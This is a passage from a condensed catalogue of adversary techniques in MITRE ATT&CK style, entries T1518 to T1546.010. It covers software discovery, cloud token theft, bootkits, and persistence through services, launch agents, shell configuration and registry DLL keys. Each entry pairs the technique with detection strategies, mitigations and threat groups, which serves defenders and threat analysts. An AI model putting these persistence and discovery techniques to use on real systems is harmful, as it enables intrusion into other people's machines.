Adversaries may attempt to get a listing of software and software versions that are installed on a system or in a cloud environment. Adversaries may use the information from Software Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. Such software may be deployed widely across the environment for configuration management or security reasons, such as Software Deployment Tools, and may allow adversaries broad access to infect devices or move laterally. Adversaries may attempt to enumerate software for a variety of reasons, such as figuring out what security measures are present or 
Detection: Multi-Platform Software Discovery Behavior Chain - Adversary spawns a process or script to enumerate installed software using WMI, registry, or PowerShell, potentially followed by additional discovery or evasion behavior.
Used by: APT38, BRONZE BUTLER, HEXANE, Inception, MuddyWater, Mustang Panda

### T1518.001 Security Software Discovery
Tactics: discovery. Platforms: IaaS, Linux, macOS, Windows.
Adversaries may attempt to get a listing of security software, configurations, defensive tools, and sensors that are installed on a system or in a cloud environment. This may include things such as cloud monitoring agents and anti-virus. Adversaries may use the information from Security Software Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. Example commands that can be used to obtain security software information are netsh, `reg query` with Reg, `dir` with cmd, and Tasklist, but other indicators of discovery behavior may be more specific to the type of software or security s
Detection: Security Software Discovery Across Platforms - Adversary executes commands to enumerate installed antivirus, EDR, or firewall agents using WMI, registry queries, and built-in tools (e.g., tasklist, netsh, sc query). Correlated with elevated process privileges or scripting engine usage.
Used by: APT38, APT42, Aquatic Panda, BlackByte, Cobalt Group, Darkhotel

### T1518.002 Backup Software Discovery
Tactics: discovery. Platforms: Windows, macOS, Linux.
Adversaries may attempt to get a listing of backup software or configurations that are installed on a system. Adversaries may use this information to shape follow-on behaviors, such as Data Destruction, Inhibit System Recovery, or Data Encrypted for Impact. Commands that can be used to obtain security software information are netsh, `reg query` with Reg, `dir` with cmd, and Tasklist, but other indicators of discovery behavior may be more specific to the type of software or security system the adversary is looking for, such as Veeam, Acronis, Dropbox, or Paragon.
Detection: Backup Software Discovery via CLI, Registry, and Process Inspection (T1518.002) - Defender observes execution of commands like `tasklist`, `sc query`, `reg query`, or PowerShell WMI/Registry queries targeting known backup products (e.g., Veeam, Acronis, CrashPlan). Behavior often includes parent-child lineage involving P
Used by: Wizard Spider

### T1525 Implant Internal Image
Tactics: persistence. Platforms: IaaS, Containers.
Adversaries may implant cloud or container images with malicious code to establish persistence after gaining access to an environment. Amazon Web Services (AWS) Amazon Machine Images (AMIs), Google Cloud Platform (GCP) Images, and Azure Images as well as popular container runtimes such as Docker can be implanted or backdoored. Unlike Upload Malware, this technique focuses on adversaries implanting an image in a registry within a victim’s environment. Depending on how the infrastructure is provisioned, this could provide persistent access if the infrastructure provisioning tool is instructed to always use the latest image. A tool has been developed to facilitate planting backdoors in cloud co
Detection: Detection Strategy for T1525 – Implant Internal Image - Implantation of malicious code into container images followed by registry push and use in new deployments.
Mitigations: Code Signing; Privileged Account Management; Audit

### T1526 Cloud Service Discovery
Tactics: discovery. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
An adversary may attempt to enumerate the cloud services running on a system after gaining access. These methods can differ from platform-as-a-service (PaaS), to infrastructure-as-a-service (IaaS), or software-as-a-service (SaaS). Many services exist throughout the various cloud providers and can include Continuous Integration and Continuous Delivery (CI/CD), Lambda Functions, Entra ID, etc. They may also include security services, such as AWS GuardDuty and Microsoft Defender for Cloud, and logging services, such as AWS CloudTrail and Google Cloud Audit Logs. Adversaries may attempt to discover information about the services enabled throughout the environment. Azure tools and APIs, such as t
Detection: Detection Strategy for Cloud Service Discovery - Unusual enumeration of services and resources through cloud APIs such as AWS CLI `describe-*`, Azure Resource Manager queries, or GCP project listings. Defender perspective includes anomalous API calls, unexpected volume of service enumerat
Used by: Storm-0501

### T1528 Steal Application Access Token
Tactics: credential-access. Platforms: Containers, IaaS, Identity Provider, Office Suite, SaaS.
Adversaries can steal application access tokens as a means of acquiring credentials to access remote systems and resources. Application access tokens are used to make authorized API requests on behalf of a user or service and are commonly used as a way to access resources in cloud and container-based applications and software-as-a-service (SaaS). Adversaries who steal account API tokens in cloud and containerized environments may be able to access data and perform actions with the permissions of these accounts, which can lead to privilege escalation and further compromise of the environment. For example, in Kubernetes environments, processes running inside a container may communicate with th
Detection: Detection Strategy for T1528 - Steal Application Access Token - Access and retrieval of container service account tokens followed by unauthorized API requests using those tokens to interact with the Kubernetes API server or internal services.
Mitigations: Restrict Web-Based Content; Audit; User Training; User Account Management
Used by: APT28, APT29, ShinyHunters, TeamPCP

### T1529 System Shutdown/Reboot
Tactics: impact. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may shut down/reboot systems to interrupt access to, or aid in the destruction of, those systems. Operating systems may contain commands to initiate a shutdown/reboot of a machine or network device. In some cases, these commands may also be used to initiate a shutdown/reboot of a remote computer or network device via Network Device CLI (e.g. `reload`). They may also include shutdown/reboot of a virtual machine via hypervisor / cloud consoles or command line tools. Shutting down or rebooting systems may disrupt access to computer resources for legitimate users while also impeding incident response/recovery. Adversaries may also use Windows API functions, such as `InitializeSystemS
Detection: Multi-Platform Shutdown or Reboot Detection via Execution and Host Status Events - Correlate process execution of shutdown/reboot commands (e.g., shutdown.exe, restart-computer) with host status change logs (Event IDs 1074, 6006) and absence of related administrative context (e.g., user not in Helpdesk group).
Used by: APT37, APT38, Lazarus Group, Medusa Group

### T1530 Data from Cloud Storage
Tactics: collection. Platforms: IaaS, Office Suite, SaaS.
Adversaries may access data from cloud storage. Many IaaS providers offer solutions for online data object storage such as Amazon S3, Azure Storage, and Google Cloud Storage. Similarly, SaaS enterprise platforms such as Office 365 and Google Workspace provide cloud-based document storage to users through services such as OneDrive and Google Drive, while SaaS application providers such as Slack, Confluence, Salesforce, and Dropbox may provide cloud storage solutions as a peripheral or primary use case of their platform. In some cases, as with IaaS-based cloud storage, there exists no overarching application (such as SQL or Elasticsearch) with which to interact with the stored objects: instead
Detection: Multi-Platform Cloud Storage Exfiltration Behavior Chain - Spike in object access from new IAM user or role followed by data exfiltration to external IPs
Mitigations: User Account Management; Encrypt Sensitive Information; Restrict File and Directory Permissions; Filter Network Traffic; Audit
Used by: APT42, Fox Kitten, HAFNIUM, Scattered Spider, ShinyHunters, Storm-0501

### T1531 Account Access Removal
Tactics: impact. Platforms: Linux, macOS, Windows, SaaS, IaaS, Office Suite, ESXi.
Adversaries may interrupt availability of system and network resources by inhibiting access to accounts utilized by legitimate users. Accounts may be deleted, locked, or manipulated (ex: changed credentials, revoked permissions for SaaS platforms such as Sharepoint) to remove access to accounts. Adversaries may also subsequently log off and/or perform a System Shutdown/Reboot to set malicious changes into place. In Windows, Net utility, `Set-LocalUser` and `Set-ADAccountPassword` PowerShell cmdlets may be used by adversaries to modify user accounts. Accounts could also be disabled by Group Policy. In Linux, the `passwd` utility may be used to change passwords. On ESXi servers, accounts can b
Detection: Account Access Removal via Multi-Platform Audit Correlation - Correlated user account modification (reset, disable, deletion) events with anomalous process lineage (e.g., PowerShell or net.exe from an interactive session), especially outside of IT admin change windows or by non-admin users.
Used by: Akira, LAPSUS$

### T1534 Internal Spearphishing
Tactics: lateral-movement. Platforms: Linux, macOS, Office Suite, SaaS, Windows.
After they already have access to accounts or systems within the environment, adversaries may use internal spearphishing to gain access to additional information or compromise other users within the same organization. Internal spearphishing is multi-staged campaign where a legitimate account is initially compromised either by controlling the user's device or by compromising the account credentials of the user. Adversaries may then attempt to take advantage of the trusted internal account to increase the likelihood of tricking more victims into falling for phish attempts, often incorporating Impersonation. For example, adversaries may leverage Spearphishing Attachment or Spearphishing Link as
Detection: Internal Spearphishing via Trusted Accounts - Sequence of internal email sent from a recently compromised user account (preceded by abnormal logon or device activity), with attachments or links leading to execution or credential harvesting. Defender observes: internal mail delivery to 
Used by: APT-C-36, Gamaredon Group, HEXANE, Kimsuky, Leviathan, MuddyWater

### T1535 Unused/Unsupported Cloud Regions
Tactics: stealth. Platforms: IaaS.
Adversaries may create cloud instances in unused geographic service regions in order to evade detection. Access is usually obtained through compromising accounts used to manage cloud infrastructure. Cloud service providers often provide infrastructure throughout the world in order to improve performance, provide redundancy, and allow customers to meet compliance requirements. Oftentimes, a customer will only use a subset of the available regions and may not actively monitor other regions. If an adversary creates resources in an unused region, they may be able to operate undetected. A variation on this behavior takes advantage of differences in functionality across cloud regions. An adversary
Detection: Detection of Adversary Use of Unused or Unsupported Cloud Regions (IaaS) - Detects creation of cloud instances, services, or resources in normally unused or unsupported regions, especially following initial account access or credential use from known regions. Correlates resource provisioning across regions with ab
Mitigations: Software Configuration

### T1537 Transfer Data to Cloud Account
Tactics: exfiltration. Platforms: IaaS, Office Suite, SaaS.
Adversaries may exfiltrate data by transferring the data, including through sharing/syncing and creating backups of cloud environments, to another cloud account they control on the same service. A defender who is monitoring for large transfers to outside the cloud environment through normal file transfers or over command and control channels may not be watching for data transfers to another account within the same cloud provider. Such transfers may utilize existing cloud provider APIs and the internal address space of the cloud provider to blend into normal traffic or avoid data transfers over external network interfaces. Adversaries may also use cloud-native mechanisms to share victim data 
Detection: Cross-Platform Detection of Data Transfer to Cloud Account - Detects snapshot sharing, backup exports, or data object transfers from victim-owned cloud accounts to other cloud identities within the same provider (e.g., AWS, Azure) using snapshot sharing, S3 bucket policy updates, or SAS URI generatio
Mitigations: Data Loss Prevention; User Account Management; Software Configuration; Filter Network Traffic
Used by: INC Ransom, RedCurl, Storm-0501

### T1538 Cloud Service Dashboard
Tactics: discovery. Platforms: IaaS, SaaS, Office Suite, Identity Provider.
An adversary may use a cloud service dashboard GUI with stolen credentials to gain useful information from an operational cloud environment, such as specific services, resources, and features. For example, the GCP Command Center can be used to view all assets, review findings of potential security risks, and run additional queries, such as finding public IP addresses and open ports. Depending on the configuration of the environment, an adversary may be able to enumerate more information via the graphical dashboard than an API. This also allows the adversary to gain information without manually making any API requests.
Detection: Detection of Cloud Service Dashboard Usage via GUI-Based Cloud Access - Detects web console login events followed by read-only or metadata retrieval activity from GUI sources (e.g., browser session, mobile client) rather than API/CLI sources. Correlates across CloudTrail, IAM identity logs, and user-agent conte
Mitigations: User Account Management
Used by: Scattered Spider

### T1539 Steal Web Session Cookie
Tactics: credential-access. Platforms: Linux, macOS, Office Suite, SaaS, Windows.
An adversary may steal web application or service session cookies and use them to gain access to web applications or Internet services as an authenticated user without needing credentials. Web applications and services often use session cookies as an authentication token after a user has authenticated to a website. Cookies are often valid for an extended period of time, even if the web application is not actively used. Cookies can be found on disk, in the process memory of the browser, and in network traffic to remote systems. Additionally, other applications on the targets machine might store sensitive authentication cookies in memory (e.g. apps which authenticate to cloud services). Sessio
Detection: Detection of Web Session Cookie Theft via File, Memory, and Network Artifacts - Detects suspicious access to browser session cookie storage (e.g., Chrome’s `Cookies` SQLite DB) or memory reads of browser processes. Anomalous injection or memory dump utilities targeting browser processes such as `chrome.exe`, `firefox.e
Mitigations: Audit; Software Configuration; Restrict Web-Based Content; Multi-factor Authentication; Update Software
Used by: APT42, Evilnum, Kimsuky, Lotus Blossom, LuminousMoth, Sandworm Team

### T1542 Pre-OS Boot
Tactics: stealth, persistence. Platforms: Linux, macOS, Network Devices, Windows.
Adversaries may abuse Pre-OS Boot mechanisms as a way to establish persistence on a system. During the booting process of a computer, firmware and various startup services are loaded before the operating system. These programs control flow of execution before the operating system takes control. Adversaries may overwrite data in boot drivers or firmware such as BIOS (Basic Input/Output System) and The Unified Extensible Firmware Interface (UEFI) to persist on systems at a layer below the operating system. This can be particularly difficult to detect as malware at this level will not be detected by host software-based defenses.
Detection: Detection Strategy for T1542 Pre-OS Boot - Unusual modification of boot records (MBR, VBR) or EFI partitions not associated with legitimate patch cycles or OS upgrades. Registry or WMI events associated with firmware update tools executed from unexpected parent processes. API calls 
Mitigations: Limit Access to Resource Over Network; Audit; Update Software; Privileged Account Management; Boot Integrity

### T1542.001 System Firmware
Tactics: stealth, persistence. Platforms: Network Devices, Windows.
Adversaries may modify system firmware to persist on systems.The BIOS (Basic Input/Output System) and The Unified Extensible Firmware Interface (UEFI) or Extensible Firmware Interface (EFI) are examples of system firmware that operate as the software interface between the operating system and hardware of a computer. System firmware like BIOS and (U)EFI underly the functionality of a computer and may be modified by an adversary to perform or assist in malicious activity. Capabilities exist to overwrite the system firmware, which may give sophisticated adversaries a means to install malicious firmware updates as a means of persistence on a system that may be difficult to detect.
Detection: Detection Strategy for T1542.001 Pre-OS Boot: System Firmware - Unexpected write operations to BIOS/UEFI firmware regions or EFI boot partitions that do not correlate with legitimate vendor firmware updates. API calls or utilities such as fwupdate.exe or vendor flash tools executed from non-administrati
Mitigations: Boot Integrity; Update Software; Privileged Account Management

### T1542.002 Component Firmware
Tactics: stealth, persistence. Platforms: Windows, Linux, macOS.
Adversaries may modify component firmware to persist on systems. Some adversaries may employ sophisticated means to compromise computer components and install malicious firmware that will execute adversary code outside of the operating system and main system firmware or BIOS. This technique may be similar to System Firmware but conducted upon other system components/devices that may not have the same capability or level of integrity checking. Malicious component firmware could provide both a persistent level of access to systems despite potential typical failures to maintain access and hard disk re-images, as well as a way to evade host software-based defenses and integrity checks.
Detection: Detection Strategy for T1542.002 Pre-OS Boot: Component Firmware - Detection of anomalous driver and firmware interactions, including unsigned or unexpected firmware updates, driver loads linked to hardware components, and suspicious use of privileged APIs to read/write firmware or controller memory.
Mitigations: Update Software
Used by: Equation

### T1542.003 Bootkit
Tactics: stealth, persistence. Platforms: Linux, Windows.
Adversaries may use bootkits to persist on systems. A bootkit is a malware variant that modifies the boot sectors of a hard drive, allowing malicious code to execute before a computer's operating system has loaded. Bootkits reside at a layer below the operating system and may make it difficult to perform full remediation unless an organization suspects one was used and can act accordingly. In BIOS systems, a bootkit may modify the Master Boot Record (MBR) and/or Volume Boot Record (VBR). The MBR is the section of disk that is first loaded after completing hardware initialization by the BIOS. It is the location of the boot loader. An adversary who has raw access to the boot drive may overwrit
Detection: Detection Strategy for File Creation or Modification of Boot Files - Detection of raw access to physical drives, modification of boot records (MBR/VBR), and suspicious file creation or alteration within the EFI System Partition (ESP). Correlates privileged process execution with low-level disk modification a
Mitigations: Boot Integrity; Privileged Account Management
Used by: APT28, APT41, Lazarus Group

### T1542.004 ROMMONkit
Tactics: stealth, persistence. Platforms: Network Devices.
Adversaries may abuse the ROM Monitor (ROMMON) by loading an unauthorized firmware with adversary code to provide persistent access and manipulate device behavior that is difficult to detect. ROMMON is a Cisco network device firmware that functions as a boot loader, boot image, or boot helper to initialize hardware and software when the platform is powered on or reset. Similar to TFTP Boot, an adversary may upgrade the ROMMON image locally or remotely (for example, through TFTP) with adversary code and restart the device in order to overwrite the existing ROMMON image. This provides adversaries with the means to update the ROMMON to gain persistence on a system in a way that may be difficult
Detection: Detection Strategy for T1542.004 Pre-OS Boot: ROMMONkit - Detection of anomalous ROMMON image changes or upgrades, unexpected reboots following firmware updates, and unauthorized use of firmware upgrade commands or TFTP transfers. Correlation of config modification, privilege escalation, and boot 
Mitigations: Boot Integrity; Audit; Network Intrusion Prevention

### T1542.005 TFTP Boot
Tactics: stealth, persistence. Platforms: Network Devices.
Adversaries may abuse netbooting to load an unauthorized network device operating system from a Trivial File Transfer Protocol (TFTP) server. TFTP boot (netbooting) is commonly used by network administrators to load configuration-controlled network device images from a centralized management server. Netbooting is one option in the boot sequence and can be used to centralize, manage, and control device images. Adversaries may manipulate the configuration on the network device specifying use of a malicious TFTP server, which may be used in conjunction with Modify System Image to load a modified image on device startup or reset. The unauthorized image allows adversaries to modify device configu
Detection: Detection Strategy for T1542.005 Pre-OS Boot: TFTP Boot - Detection of unauthorized changes to boot configurations pointing to TFTP servers, unusual firmware loads during netbooting, or suspicious TFTP traffic. Correlation of boot config modifications, command history logs, and unexpected system i
Mitigations: Network Intrusion Prevention; Operating System Configuration; Privileged Account Management; Limit Access to Resource Over Network; Audit

### T1543 Create or Modify System Process
Tactics: persistence, privilege-escalation. Platforms: Containers, Linux, macOS, Windows.
Adversaries may create or modify system-level processes to repeatedly execute malicious payloads as part of persistence. When operating systems boot up, they can start processes that perform background system functions. On Windows and Linux, these system processes are referred to as services. On macOS, launchd processes known as Launch Daemon and Launch Agent are run to finish system initialization and load user specific parameters. Adversaries may install new services, daemons, or agents that can be configured to execute at startup or a repeatable interval in order to establish persistence. Similarly, adversaries may modify existing services, daemons, or agents to achieve the same effect. S
Detection: Detection of System Process Creation or Modification Across Platforms - Detects command-line or API-based creation/modification of Windows Services via `sc.exe`, `powershell.exe`, `services.exe`, or `ChangeServiceConfig`. Looks for creation/modification of autostart services via registry changes, file drops to…
Mitigations: User Account Management; Behavior Prevention on Endpoint; Limit Software Installation; Privileged Account Management; Operating System Configuration

### T1543.001 Launch Agent
Tactics: persistence, privilege-escalation. Platforms: macOS.
Adversaries may create or modify launch agents to repeatedly execute malicious payloads as part of persistence. When a user logs in, a per-user launchd process is started which loads the parameters for each launch-on-demand user agent from the property list (.plist) file found in `/System/Library/LaunchAgents`, `/Library/LaunchAgents`, and `~/Library/LaunchAgents`. Property list files use the `Label`, `ProgramArguments `, and `RunAtLoad` keys to identify the Launch Agent's name, executable location, and execution time. Launch Agents are often installed to perform updates to programs, launch user specified programs at login, or to conduct other developer tasks. Launch Agents can also be execu
Detection: Detection of Launch Agent Creation or Modification on macOS - Detects creation or modification of user-level Launch Agents in monitored directories using `.plist` files with suspicious `ProgramArguments` or `RunAtLoad` keys. Correlates file write activity with execution of `launchctl` or unsigned bina
Mitigations: Restrict File and Directory Permissions
Used by: APT38, Contagious Interview

### T1543.002 Systemd Service
Tactics: persistence, privilege-escalation. Platforms: Linux.
Adversaries may create or modify systemd services to repeatedly execute malicious payloads as part of persistence. Systemd is a system and service manager commonly used for managing background daemon processes (also known as services) and other system resources. Systemd is the default initialization (init) system on many Linux distributions replacing legacy init systems, including SysVinit and Upstart, while remaining backwards compatible. Systemd utilizes unit configuration files with the `.service` file extension to encode information about a service's process. By default, system level unit files are stored in the `/systemd/system` directory of the root owned directories (`/`). User level 
Detection: Detection of Systemd Service Creation or Modification on Linux - Detects the creation or modification of `.service` unit files in system/user-level directories, combined with execution of `systemctl`, `service`, or dynamically created drop-ins via systemd generators. Detects persistence by analyzing the 
Mitigations: User Account Management; Restrict File and Directory Permissions; Privileged Account Management; Limit Software Installation
Used by: Rocke, Scattered Spider, TeamPCP, TeamTNT

### T1543.003 Windows Service
Tactics: persistence, privilege-escalation. Platforms: Windows.
Adversaries may create or modify Windows services to repeatedly execute malicious payloads as part of persistence. When Windows boots up, it starts programs or applications called services that perform background system functions. Windows service configuration information, including the file path to the service's executable or recovery programs/commands, is stored in the Windows Registry. Adversaries may install a new service or modify an existing service to execute at startup in order to persist on a system. Service configurations can be set or modified using system utilities (such as sc.exe), by directly modifying the Registry, or by interacting directly with the Windows API. Adversaries m
Detection: Detection of Windows Service Creation or Modification - Detects creation or modification of Windows Services through command-line tools (e.g., `sc.exe`, `powershell.exe`), Registry key changes under `HKLM\System\CurrentControlSet\Services`, and service execution under SYSTEM with unsigned or ano
Mitigations: Behavior Prevention on Endpoint; Operating System Configuration; Audit; Code Signing; User Account Management
Used by: APT19, APT3, APT32, APT38, APT41, Agrius

### T1543.004 Launch Daemon
Tactics: persistence, privilege-escalation. Platforms: macOS.
Adversaries may create or modify Launch Daemons to execute malicious payloads as part of persistence. Launch Daemons are plist files used to interact with Launchd, the service management framework used by macOS. Launch Daemons require elevated privileges to install, are executed for every user on a system prior to login, and run in the background without the need for user interaction. During the macOS initialization startup, the launchd process loads the parameters for launch-on-demand system-level daemons from plist files found in `/System/Library/LaunchDaemons/` and `/Library/LaunchDaemons/`. Required Launch Daemons parameters include a `Label` to identify the task, `Program` to provide a 
Detection: Detection Strategy for Launch Daemon Creation or Modification (macOS) - Creation or modification of `.plist` files in /Library/LaunchDaemons/, especially those with suspicious Program or ProgramArguments paths, combined with execution activity under launchd with elevated privileges. Detectable through correlate
Mitigations: User Account Management; Audit
Used by: APT38

### T1543.005 Container Service
Tactics: persistence, privilege-escalation. Platforms: Containers.
Adversaries may create or modify container or container cluster management tools that run as daemons, agents, or services on individual hosts. These include software for creating and managing individual containers, such as Docker and Podman, as well as container cluster node-level agents such as kubelet. By modifying these services, an adversary may be able to achieve persistence or escalate their privileges on a host. For example, by using the `docker run` or `podman run` command with the `restart=always` directive, a container can be configured to persistently restart on the host. A user with access to the (rootful) docker command may also be able to escalate their privileges on the host. 
Detection: Detect persistent or elevated container services via container runtime or cluster manipulation - Correlate the creation or modification of containers using restart policies (e.g., 'always') or DaemonSets with elevated host access, service account misuse, or privileged container contexts. Watch for manipulation of systemd units involvin
Mitigations: Software Configuration; User Account Management
Used by: Salt Typhoon

### T1546 Event Triggered Execution
Tactics: privilege-escalation, persistence. Platforms: Linux, macOS, Windows, SaaS, IaaS, Office Suite.
Adversaries may establish persistence and/or elevate privileges using system mechanisms that trigger execution based on specific events. Various operating systems have means to monitor and subscribe to events such as logons or other user activity such as running specific applications/binaries. Cloud environments may also support various functions and services that monitor and can be invoked in response to specific cloud events. Adversaries may abuse these mechanisms as a means of maintaining persistent access to a victim via repeatedly executing malicious code. After gaining access to a victim system, adversaries may create/modify event triggers to point to malicious content that will be exe
Detection: Behavioral Detection of Event Triggered Execution Across Platforms - Correlates unexpected modifications to WMI event filters, scheduled task triggers, or registry autorun keys with subsequent execution of non-standard binaries by SYSTEM-level processes.
Mitigations: Privileged Account Management; Update Software

### T1546.001 Change Default File Association
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence by executing malicious content triggered by a file type association. When a file is opened, the default program used to open the file (also called the file association or handler) is checked. File association selections are stored in the Windows Registry and can be edited by users, administrators, or programs that have Registry access or by administrators using the built-in assoc utility. Applications can modify the file association for a given file extension to call an arbitrary program when a file with the given extension is opened. System file associations are listed under `HKEY_CLASSES_ROOT\.[extension]`, for example `HKEY_CLASSES_ROOT\.txt`. The ent
Detection: Detect Default File Association Hijack via Registry & Execution Correlation on Windows - Detects modification of registry keys used for default file handlers, followed by anomalous process execution from user-initiated file opens. This includes tracking changes under HKCU and HKCR for file extension mappings, and correlating th
Used by: Kimsuky

### T1546.002 Screensaver
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence by executing malicious content triggered by user inactivity. Screensavers are programs that execute after a configurable time of user inactivity and consist of Portable Executable (PE) files with a .scr file extension. The Windows screensaver application scrnsave.scr is located in `C:\Windows\System32\`, and `C:\Windows\sysWOW64\` on 64-bit Windows systems, along with screensavers included with base Windows installations. The following screensaver settings are stored in the Registry (`HKCU\Control Panel\Desktop\`) and could be manipulated to achieve persistence: * `SCRNSAVE.exe` - set to malicious PE path * `ScreenSaveActive` - set to '1' to enable the s
Detection: Detect Screensaver-Based Persistence via Registry and Execution Chains - Unusual screensaver (.scr) executions correlated with recent registry modifications to HKCU\Control Panel\Desktop values such as SCRNSAVE.exe, ScreenSaveTimeout, and ScreenSaveActive. Detection focuses on PE image paths not consistent with 
Mitigations: Execution Prevention; Disable or Remove Feature or Program

### T1546.003 Windows Management Instrumentation Event Subscription
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence and elevate privileges by executing malicious content triggered by a Windows Management Instrumentation (WMI) event subscription. WMI can be used to install event filters, providers, consumers, and bindings that execute code when a defined event occurs. Examples of events that may be subscribed to are the wall clock time, user login, or the computer's uptime. Adversaries may use the capabilities of WMI to subscribe to an event and execute arbitrary code when that event occurs, providing persistence on a system. Adversaries may also compile WMI scripts – using `mofcomp.exe` –into Windows Management Object (MOF) files (.mof extension) that can be used to c
Detection: Detect WMI Event Subscription for Persistence via WmiPrvSE Process and MOF Compilation - Monitor for creation of WMI EventFilter, EventConsumer, and FilterToConsumerBinding objects through WMI or MOF file execution. Detect command-line execution of `mofcomp.exe`, usage of `Register-WmiEvent` via PowerShell, and anomalous child 
Mitigations: User Account Management; Privileged Account Management; Behavior Prevention on Endpoint
Used by: APT29, APT33, Blue Mockingbird, FIN8, HEXANE, Leviathan

### T1546.004 Unix Shell Configuration Modification
Tactics: privilege-escalation, persistence. Platforms: Linux, macOS.
Adversaries may establish persistence through executing malicious commands triggered by a user’s shell. User Unix Shells execute several configuration scripts at different points throughout the session based on events. For example, when a user opens a command-line interface or remotely logs in (such as via SSH) a login shell is initiated. The login shell executes scripts from the system (`/etc`) and the user’s home directory (`~/`) to configure the environment. All login shells on a system use /etc/profile when initiated. These configuration scripts run at the permission level of their directory and are often used to set environment variables, create aliases, and customize the user’s environ
Detection: Detect Shell Configuration Modification for Persistence via Event-Triggered Execution - Detects modification of shell startup/logout scripts such as ~/.bashrc, ~/.bash_profile, or /etc/profile, followed by anomalous process execution or network connections upon interactive or remote shell login.
Mitigations: Restrict File and Directory Permissions
Used by: Contagious Interview

### T1546.005 Trap
Tactics: privilege-escalation, persistence. Platforms: macOS, Linux.
Adversaries may establish persistence by executing malicious content triggered by an interrupt signal. The `trap` command allows programs and shells to specify commands that will be executed upon receiving interrupt signals. A common situation is a script allowing for graceful termination and handling of common keyboard interrupts like `ctrl+c` and `ctrl+d`. Adversaries can use this to register code to be executed when the shell encounters specific interrupts as a persistence mechanism. Trap commands are of the following format `trap 'command list' signals` where "command list" will be executed when "signals" are received.
Detection: Detection Strategy for Event Triggered Execution via Trap (T1546.005) - Correlate file modifications in shell startup scripts (e.g., .bashrc, .profile) with embedded `trap` commands and observe if those changes are followed by the unexpected execution of child processes when terminal signals (e.g., SIGINT) are 

### T1546.006 LC_LOAD_DYLIB Addition
Tactics: privilege-escalation, persistence. Platforms: macOS.
Adversaries may establish persistence by executing malicious content triggered by the execution of tainted binaries. Mach-O binaries have a series of headers that are used to perform certain operations when a binary is loaded. The LC_LOAD_DYLIB header in a Mach-O binary tells macOS and OS X which dynamic libraries (dylibs) to load during execution time. These can be added ad-hoc to the compiled binary as long as adjustments are made to the rest of the fields and dependencies. There are tools available to perform these changes. Adversaries may modify Mach-O binary headers to load and execute malicious dylibs every time the binary is executed. Although any changes will invalidate digital signa
Detection: Detection Strategy for LC_LOAD_DYLIB Modification in Mach-O Binaries on macOS - Detection focuses on unauthorized modification of Mach-O binaries to include LC_LOAD_DYLIB headers pointing to malicious dylibs. Behavior is identified via a chain of file metadata changes, removal of code signatures, and subsequent anomalo
Mitigations: Audit; Execution Prevention; Code Signing

### T1546.007 Netsh Helper DLL
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence by executing malicious content triggered by Netsh Helper DLLs. Netsh.exe (also referred to as Netshell) is a command-line scripting utility used to interact with the network configuration of a system. It contains functionality to add helper DLLs for extending functionality of the utility. The paths to registered netsh.exe helper DLLs are entered into the Windows Registry at `HKLM\SOFTWARE\Microsoft\Netsh`. Adversaries can use netsh.exe helper DLLs to trigger execution of arbitrary code in a persistent manner. This execution would take place anytime netsh.exe is executed, which could happen automatically, with another persistence technique, or if other so
Detection: Detection Strategy for Netsh Helper DLL Persistence via Registry and Child Process Monitoring (Windows) - Detection focuses on monitoring registry modifications under HKLM\SOFTWARE\Microsoft\Netsh that indicate the addition of helper DLLs, followed by anomalous child process activity or module load behavior initiated by netsh.exe. These behavio

### T1546.008 Accessibility Features
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by accessibility features. Windows contains accessibility features that may be launched with a key combination before a user has logged in (ex: when the user is on the Windows logon screen). An adversary can modify the way these programs are launched to get a command prompt or backdoor without logging in to the system. Two common accessibility programs are `C:\Windows\System32\sethc.exe`, launched when the shift key is pressed five times and `C:\Windows\System32\utilman.exe`, launched when the Windows + U key combination is pressed. The sethc.exe program is often referred to as "sticky ke
Detection: Detection Strategy for Accessibility Feature Hijacking via Binary Replacement or Registry Modification - Defenders can observe suspicious replacement or tampering of system accessibility binaries (e.g., utilman.exe, sethc.exe, osk.exe) and anomalous modifications to registry keys used to redirect accessibility programs (such as IFEO keys). Add
Mitigations: Limit Access to Resource Over Network; Operating System Configuration; Execution Prevention
Used by: APT29, APT3, APT41, Axiom, Deep Panda, Fox Kitten

### T1546.009 AppCert DLLs
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by AppCert DLLs loaded into processes. Dynamic-link libraries (DLLs) that are specified in the `AppCertDLLs` Registry key under `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager\` are loaded into every process that calls the ubiquitously used application programming interface (API) functions `CreateProcess`, `CreateProcessAsUser`, `CreateProcessWithLoginW`, `CreateProcessWithTokenW`, or `WinExec`. Similar to Process Injection, this value can be abused to obtain elevated privileges by causing a malicious DLL to be loaded and run in the context of separate processes on th
Detection: Detection Strategy for AppCert DLLs Persistence via Registry Injection - Detection of AppCert DLL abuse involves correlating registry modifications to the AppCertDLLs key with subsequent unexpected DLL load behavior during process creation events. Specifically, defenders can observe abnormal DLLs being loaded in
Mitigations: Execution Prevention

### T1546.010 AppInit DLLs
Tactics: privilege-escalation, persistence. Platforms: Windows.
Adversaries may establish persistence and/or elevate privileges by executing malicious content triggered by AppInit DLLs loaded into processes. Dynamic-link libraries (DLLs) that are specified in the `AppInit_DLLs` value in the Registry keys `HKEY_LOCAL_MACHINE\Software\Microsoft\Windows NT\CurrentVersion\Windows` or `HKEY_LOCAL_MACHINE\Software\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Windows` are loaded by user32.dll into every process that loads user32.dll. In practice this is nearly every program, since user32.dll is a very common library. Similar to Process Injection, these values can be abused to obtain elevated privileges by causing a malicious DLL to be loaded and run in the c
Detection: Detection Strategy for Event Triggered Execution: AppInit DLLs (Windows) - Registry key modification to AppInit_DLLs value followed by anomalous DLL loading by processes importing user32.dll, especially unsigned or uncommon DLLs, suggesting unauthorized AppInit persistence or privilege escalation.
Mitigations: Execution Prevention; Update Software
Used by: APT39

### T1546.011 Application Shimming
